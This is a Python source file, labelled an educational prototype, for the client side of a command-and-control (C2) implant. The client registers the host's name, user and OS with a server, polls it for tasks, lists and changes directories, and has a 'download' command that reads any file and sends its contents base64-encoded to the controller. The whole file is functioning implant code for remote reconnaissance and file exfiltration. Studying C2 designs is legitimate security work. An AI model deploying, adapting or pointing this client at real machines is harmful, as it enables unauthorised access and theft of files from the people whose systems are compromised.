"""
C2 Educational Prototype - Client
Polls the server for tasks, executes them, and reports results.
"""

import os
import sys
import time
import uuid
import json
import socket
import base64
import requests

SERVER_URL = "http://localhost:5000"
POLL_INTERVAL = 3  # seconds


def get_client_info():
    return {
        "hostname": socket.gethostname(),
        "username": os.getlogin(),
        "os": sys.platform,
        "cwd": os.getcwd(),
    }


def register(session, client_id):
    """Register this client with the server."""
    info = get_client_info()
    info["client_id"] = client_id
    resp = session.post(f"{SERVER_URL}/api/register", json=info)
    resp.raise_for_status()
    print(f"[+] Registered as {client_id}")


def poll_task(session, client_id):
    """Check if the server has a pending task for us."""
    resp = session.get(f"{SERVER_URL}/api/tasks/{client_id}")
    resp.raise_for_status()
    data = resp.json()
    if data.get("task"):
        return data["task"]
    return None


def submit_result(session, client_id, task_id, result):
    """Send task result back to the server."""
    session.post(
        f"{SERVER_URL}/api/results/{client_id}",
        json={"task_id": task_id, "result": result},
    )


def handle_task(task):
    """Execute a task and return the result."""
    cmd = task["command"]
    args = task.get("args", "")

    if cmd == "ls":
        return do_ls(args)
    elif cmd == "cd":
        return do_cd(args)
    elif cmd == "download":
        return do_download(args)
    elif cmd == "pwd":
        return {"output": os.getcwd()}
    elif cmd == "ping":
        return {"output": "pong"}
    else:
        return {"error": f"Unknown command: {cmd}"}


def do_ls(path):
    """List directory contents."""
    target = path if path else "."
    try:
        entries = []
        for name in os.listdir(target):
            full = os.path.join(target, name)
            is_dir = os.path.isdir(full)
            try:
                size = os.path.getsize(full) if not is_dir else 0
            except OSError:
                size = 0
            entries.append({"name": name, "is_dir": is_dir, "size": size})
        entries.sort(key=lambda e: (not e["is_dir"], e["name"].lower()))
        return {"entries": entries, "path": os.path.abspath(target)}
    except Exception as e:
        return {"error": str(e)}


def do_cd(path):
    """Change working directory."""
    if not path:
        return {"error": "No path provided"}
    try:
        os.chdir(path)
        return {"output": f"Changed to {os.getcwd()}"}
    except Exception as e:
        return {"error": str(e)}


def do_download(path):
    """Read a file and return its contents as base64."""
    if not path:
        return {"error": "No path provided"}
    try:
        abspath = os.path.abspath(path)
        size = os.path.getsize(abspath)
        if size > 50 * 1024 * 1024:  # 50MB limit
            return {"error": f"File too large: {size} bytes"}
        with open(abspath, "rb") as f:
            data = base64.b64encode(f.read()).decode("ascii")
        return {
            "filename": os.path.basename(abspath),
            "path": abspath,
            "size": size,
            "data_b64": data,
        }
    except Exception as e:
        return {"error": str(e)}


def main():
    client_id = str(uuid.uuid4())[:8]
    session = requests.Session()

    while True:
        try:
            register(session, client_id)
            break
        except requests.ConnectionError:
            print("[-] Server not available, retrying in 5s...")
            time.sleep(5)

    print(f"[*] Polling every {POLL_INTERVAL}s. Press Ctrl+C to stop.")
    while True:
        try:
            task = poll_task(session, client_id)
            if task:
                print(f"[*] Got task: {task['command']} {task.get('args', '')}")
                result = handle_task(task)
                submit_result(session, client_id, task["id"], result)
            time.sleep(POLL_INTERVAL)
        except requests.ConnectionError:
            print("[-] Lost connection, retrying...")
            time.sleep(5)
        except KeyboardInterrupt:
            print("\n[*] Shutting down.")
            break


if __name__ == "__main__":
    main()
